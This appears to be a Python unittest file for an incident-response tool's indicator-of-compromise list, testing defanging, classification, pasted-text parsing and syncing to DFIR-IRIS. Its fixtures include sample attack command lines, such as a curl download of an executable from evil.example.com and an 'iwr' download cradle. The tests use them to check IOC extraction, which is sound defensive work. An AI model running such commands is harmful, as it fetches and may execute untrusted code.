"""The IOC list: reading values, found and added entries, what reaches DFIR-IRIS, and roles.
python -m unittest tests.test_ioc"""
import json
import unittest
from unittest import mock

from fastapi import HTTPException

from . import test_iris  # first: it sets the data folder that app reads when it is imported
from .test_iris import req

from app import ioc, iocapi, iris, irisapi, main, store


class Values(unittest.TestCase):
    def test_types(self):
        for text, want in {
            "hxxps://Evil[.]Example[.]com/A?b=C": ("url", "https://evil.example.com/A?b=C"),
            "http://user:Pass@EVIL.example.com:8080/x": ("url", "http://user:Pass@evil.example.com:8080/x"),
            " Evil.Example.com. ": ("domain", "evil.example.com"), "evil(dot)example(dot)com": ("domain", "evil.example.com"),
            "8.8.8[.]8:443": ("ip", "8.8.8.8"), "2001:DB8::1": ("ip", "2001:db8::1"), "[2001:db8::1]:443": ("ip", "2001:db8::1"),
            "A" * 64: ("sha256", "a" * 64), "b" * 40: ("sha1", "b" * 40), "c" * 32: ("md5", "c" * 32),
            "bad[@]evil[.]example": ("email", "bad@evil.example"), "Evil.exe": ("filename", "Evil.exe"),
            r'"C:\Program Files\x\Evil.exe"': ("file-path", r"C:\Program Files\x\Evil.exe"), r"\\srv\share\a": ("file-path", r"\\srv\share\a"),
            "/tmp/.x/Run": ("file-path", "/tmp/.x/Run"), r"HKLM\Software\Run": ("regkey", r"HKLM\Software\Run"),
        }.items():
            self.assertEqual(ioc.classify(text), want, text)

    def test_refused(self):
        for text in ("", "hello", "10.0.0.0/8", "http://", "1.2.3", "d41d8cd98f00b204e9800998ecf8427e", "x" * 1001,
                     "http://a.example/<script>", "evil.exe\u202egpj", '/tmp/"x', "http://[bad/", "http://a.example:99999999/"):
            with self.assertRaises(ValueError, msg=text):
                ioc.classify(text)

    def test_chosen_type(self):
        self.assertEqual(ioc.classify("install.sh", "domain"), ("domain", "install.sh"))
        self.assertEqual(ioc.classify("my tool.exe", "filename"), ("filename", "my tool.exe"))
        for text, want in (("8.8.8.8", "domain"), ("evil.example.com", "sha256"), ("evil.example.com", "nonsense")):
            with self.assertRaises(ValueError):
                ioc.classify(text, want)

    def test_paste(self):
        got = ioc.parse("8.8.8.8, 8.8.4.4\nhxxp://evil[.]example/a was called by (evil.exe).\n\nnothing here\nEVIL.EXE\n")
        self.assertEqual([(e["value"], e.get("type")) for e in got],
                         [("8.8.8.8", "ip"), ("8.8.4.4", "ip"), ("http://evil.example/a", "url"), ("evil.exe", "filename"), ("nothing here", None)])
        self.assertEqual(len(ioc.parse("\n".join(f"h{i}.example.com" for i in range(900)))), ioc.MAX_PASTE)

    def test_whole_values_only(self):
        text = ioc.row_text({"a": "GET http://evil.example.com/x from 11.2.3.45", "b": json.dumps({"p": "C:\\Temp\\Evil.exe"})})
        for v, want in {"evil.example.com": True, "vil.example.com": False, "example.com": False, "evil.example": False, "1.2.3.4": False,
                        "11.2.3.45": True, "evil.exe": True, r"C:\Temp\evil.exe": True, "http://evil.example.com/x": True}.items():
            self.assertEqual(ioc.mentions(v, text), want, v)

    def test_warning(self):
        for kind, v, want in (("ip", "10.1.1.1", True), ("ip", "8.8.8.8", False), ("domain", "srv.corp.example", True), ("domain", "evil.example", False),
                              ("url", "http://logtest.local/a", True), ("url", "http://192.168.1.1/a", True), ("url", "https://evil.example/a?token=1", True),
                              ("url", "https://u:p@evil.example/", True), ("url", "https://evil.example/a", False), ("email", "a@corp.example", True),
                              ("filename", "evil.exe", False)):
            self.assertEqual(bool(ioc.warning(kind, v, ["corp.example"])), want, v)


class Lists(test_iris.Base):
    EVIL = "curl http://evil.example.com/a.exe 8.8.4.4 SHA256=" + "c" * 64

    def add(self, *values, user="ayse", **f):
        return iocapi.save(self.iid, iocapi.SaveReq(iocs=[iocapi.Entry(value=v) for v in values], **f), req(user))

    def list(self): return {e["value"]: e for e in iocapi.listing(self.iid)["iocs"]}

    def titles(self, kind="ioc"): return {i["title"]: i for i in self.preview()["items"] if i["kind"] == kind}

    def test_found_entries_follow_the_marks(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        e = self.list()["evil.example.com"]
        self.assertEqual((e["id"], e["found"], e["verdict"], e["hosts"], e["source"][0]["row"], e["source"][0]["open"]), (None, True, "", ["PC-1"], 0, True))
        self.mark(self.a, ("benign", "Download", "", self.EVIL))
        self.assertEqual(self.list(), {})

    def test_everything_found_is_ticked(self):
        self.mark(self.a, ("suspicious", "Download", "", self.EVIL))
        self.assertEqual({k: i["tick"] for k, i in self.titles().items()}, {"evil.example.com": True, "8.8.4.4": True, "c" * 64: True})

    def test_not_an_ioc_stays_out(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        self.add("8.8.4.4", verdict="benign")
        self.assertNotIn("8.8.4.4", self.titles())
        self.assertNotIn("8.8.4.4", self.events()[0]["body"]["iocs"])
        self.assertNotIn("8.8.4.4", self.titles("note")["Summary: Case one"]["body"]["content"])
        self.assertEqual(self.list()["8.8.4.4"]["verdict"], "benign")

    def test_added_by_hand(self):
        self.assertEqual(self.add("hxxp://evil[.]example/a", "Evil.exe", note="seen in the mail"), {"added": 2, "changed": 0})
        self.assertEqual(self.add("http://EVIL.example/a", "evil.EXE"), {"added": 0, "changed": 0})  # nothing twice, note kept
        e = self.list()["Evil.exe"]
        self.assertEqual((e["verdict"], e["tlp"], e["note"], e["found"], e["created_by"]), ("suspicious", "amber", "seen in the mail", False, "ayse"))
        self.assertEqual(self.add("evil.exe", tlp="red"), {"added": 0, "changed": 1})
        self.assertEqual((self.list()["Evil.exe"]["tlp"], self.list()["Evil.exe"]["note"]), ("red", "seen in the mail"))
        iocapi.remove(self.iid, e["id"], req())
        self.assertNotIn("Evil.exe", self.list())
        with self.assertRaises(HTTPException):
            iocapi.remove(self.iid, e["id"], req())

    def test_row_offers_and_source(self):
        self.mark(self.a, ("", "Download", "", self.EVIL))
        got = iocapi.in_row(self.a, "n", 0)
        self.assertEqual([i["value"] for i in got["iocs"]], ["http://evil.example.com/a.exe", "c" * 64, "8.8.4.4", "evil.example.com"])
        self.add("http://evil.example.com/a.exe", source=iocapi.Source(case=self.a, node="n", row=0))
        self.assertEqual([i["listed"] for i in iocapi.in_row(self.a, "n", 0)["iocs"]], [True, False, False, False])
        e = self.list()["http://evil.example.com/a.exe"]
        self.assertEqual((e["hosts"], e["source"][0]["row"]), (["PC-1"], 0))
        other = self.case("PC-9", "9" * 64, "pc-9", iid=store.new_investigation("Other", "b.zip"))
        with self.assertRaises(HTTPException):
            self.add("evil.exe", source=iocapi.Source(case=other, node="n", row=0))

    def test_text_in_iris(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        self.add("evil.example.com", verdict="confirmed", note="found at PC-1 of customer X <b>")
        i = self.titles()["evil.example.com"]
        self.assertEqual(i["body"]["ioc_description"], "Added from Sungur.")  # shared between customers: no note, no host
        note = self.titles("note")["Summary: Case one"]["body"]["content"]
        self.assertIn("- `evil.example.com`: domain, confirmed, on `PC-1`. Analyst: `found at PC-1 of customer X <b>`", note)

    def test_internal_values_and_secrets_are_not_ticked(self):
        self.add("10.1.1.1", "srv.corp.example", "https://evil.example/?key=1", "https://evil.example/a")
        self.mark(self.a, ("suspicious", "x", "", "x"))
        self.assertEqual({k: i["tick"] for k, i in self.titles().items()},
                         {"10.1.1.1": False, "srv.corp.example": False, "https://evil.example/?key=1": False, "https://evil.example/a": True})

    def test_later_ioc_is_linked_to_its_event(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL + " evil.exe"))
        self.send(picks=[irisapi.Pick(key=i["key"], hash=i["hash"]) for i in self.preview()["items"] if i["title"] != "8.8.4.4"], new=self.NEW)
        c = self.iris.db[2]
        self.assertEqual(len(c["events"][1]["event_iocs"]), 2)
        # ticked only now: its event is not on the list of changes, but gets the link
        _, r = self.send(picks=[irisapi.Pick(key=i["key"], hash=i["hash"]) for i in self.preview()["items"] if i["title"] == "8.8.4.4"])
        self.assertEqual((r, len(c["events"][1]["event_iocs"])), ({"8.8.4.4": "created", "Download": "updated"}, 3))
        # added to the list later: the event changes by itself
        self.add("evil.exe")
        self.send()
        self.assertEqual((len(c["events"]), len(c["events"][1]["event_iocs"])), (1, 4))
        self.assertEqual({i["state"] for i in self.preview()["items"]}, {"sent"})

    def test_link_is_made_up_after_an_interrupted_send(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL))
        self.send(picks=[irisapi.Pick(key=i["key"], hash=i["hash"]) for i in self.preview()["items"] if i["kind"] != "ioc"], new=self.NEW)
        for v in ("8.8.4.4", "evil.example.com", "c" * 64):  # the IOCs arrived, then the connection broke
            iris._remember(2, f"ioc:{v}", self.iris.add_ioc(2, {"ioc_value": v, "ioc_type_id": 20})["ioc_id"], "h")
        self.assertEqual([i["title"] for i in self.preview()["items"] if i["state"] == "changed"], ["Download"])
        self.send()
        self.assertEqual(len(self.iris.db[2]["events"][1]["event_iocs"]), 3)
        self.assertEqual({i["state"] for i in self.preview()["items"]}, {"sent"})

    def test_edited_event_is_left_alone(self):
        self.mark(self.a, ("confirmed", "Download", "", self.EVIL + " evil.exe"))
        self.send(new=self.NEW)
        self.iris.db[2]["events"][1] = {**self.iris.db[2]["events"][1], "event_title": "Mine"}
        self.add("evil.exe")
        _, r = self.send()
        self.assertEqual((r["evil.exe"], r["Download"], self.iris.db[2]["events"][1]["event_title"]), ("created", "skipped", "Mine"))

    def test_taken_off_the_list_is_named(self):
        self.add("evil.exe")
        self.send(new=self.NEW)
        self.add("evil.exe", verdict="benign")
        self.assertEqual(self.preview()["off_list"], ["evil.exe"])
        self.assertEqual(len(self.iris.db[2]["iocs"]), 1)  # never deleted there
        iris.set_link(store.new_investigation("Second", "b.zip"), iris_case=2, name="x", customer="y")
        self.assertEqual(self.preview()["off_list"], [])  # it may belong to the other one

    def test_all_investigations(self):
        def values(): return {(e["value"], e["case"], tuple(e["hosts"])) for e in iocapi.everywhere()["iocs"]}
        other = store.new_investigation("Other", "b.zip")
        b = self.case("PC-9", "9" * 64, "pc-9", iid=other)
        iocapi.save(other, iocapi.SaveReq(iocs=[iocapi.Entry(value="evil.exe")]), req())
        self.mark(self.a, ("confirmed", "Download", "", "ping 8.8.4.4"))
        self.assertEqual(values(), {("8.8.4.4", "Case one", ("PC-1",)), ("evil.exe", "Other", ())})
        # kept lists follow every change: marks, stored IOCs, host names, names, removals
        with mock.patch.object(iris, "build", side_effect=AssertionError("read again")):
            self.assertEqual(len(values()), 2)
        store.close_case_db(b)  # the test writes rows into it
        self.mark(b, ("suspicious", "x", "", "run evil.exe from 9.9.9.9"))
        self.assertIn(("evil.exe", "Other", ("PC-9",)), values())
        self.assertIn(("9.9.9.9", "Other", ("PC-9",)), values())
        self.add("8.8.4.4", verdict="benign")
        self.assertIn("benign", [e["verdict"] for e in iocapi.everywhere()["iocs"]])
        self.mark(self.a, ("benign", "Download", "", "ping 8.8.4.4"))
        self.assertIn(("8.8.4.4", "Case one", ()), values())
        store.update_investigation(other, name="Renamed")
        store.update_case(b, host="PC-10")
        self.assertIn(("evil.exe", "Renamed", ("PC-10",)), values())
        iocapi.remove(self.iid, self.list()["8.8.4.4"]["id"], req())
        self.assertEqual({v[1] for v in values()}, {"Renamed"})

    def test_an_unreadable_case_does_not_hide_the_others(self):
        self.add("evil.exe")
        other = store.new_investigation("Broken", "b.zip")
        b = self.case("PC-9", "9" * 64, "pc-9", iid=other)
        store.close_case_db(b)
        (store.case_dir(b) / "case.duckdb").write_bytes(b"not a database" * 1000)
        got = iocapi.everywhere()
        self.assertEqual(([e["value"] for e in got["iocs"]], got["failed"]), (["evil.exe"], ["Broken"]))

    def test_urls_keep_their_case(self):
        self.add("https://evil.example/A", "https://evil.example/a")
        self.send(new=self.NEW)
        self.assertEqual({i["ioc_value"] for i in self.iris.iocs(2)}, {"https://evil.example/A", "https://evil.example/a"})

    def test_types_for_iris(self):
        self.add("8.8.8.8", "evil.exe", r"C:\Temp\evil.exe", r"HKLM\Software\Run", "a@evil.example", "https://evil.example/a", "evil.example", "d" * 32)
        self.assertEqual({i["body"]["type"] for i in self.titles().values()},
                         {"ip-any", "filename", "file-path", "regkey", "email", "url", "domain", "md5"})

    def test_roles_and_limits(self):
        self.assertEqual(iocapi.listing(self.iid)["iocs"], [])  # reading needs no role
        for call in (lambda: self.add("evil.exe", user="viewer"), lambda: iocapi.parse(self.iid, iocapi.ParseReq(text="x"), req("viewer")),
                     lambda: iocapi.remove(self.iid, 1, req("viewer")), lambda: self.add("evil.exe", verdict="x"), lambda: self.add("evil.exe", tlp="x"),
                     lambda: self.add(), lambda: self.add("<b>"), lambda: iocapi.listing("nope")):
            with self.assertRaises(HTTPException):
                call()

    def test_gone_with_the_investigation(self):
        self.add("evil.exe")
        for c in next(i for i in store.list_investigations() if i["id"] == self.iid)["cases"]:
            store.delete_case(c["id"])
        main.delete_investigation(self.iid, req("root"))
        self.assertEqual(ioc.stored(self.iid), {})

    def test_command_in_the_host_note(self):
        self.mark(self.a, ("suspicious", "Download cradle", "", "iwr http://x"), ts=None)
        a = main.analyst(self.a)
        a["marks"]["n:0"]["summary"] = ""
        main.save_analyst(self.a, a)
        self.assertIn("cmd: iwr http://x", self.titles("note")["Host PC-1"]["body"]["content"])


if __name__ == "__main__":
    unittest.main()
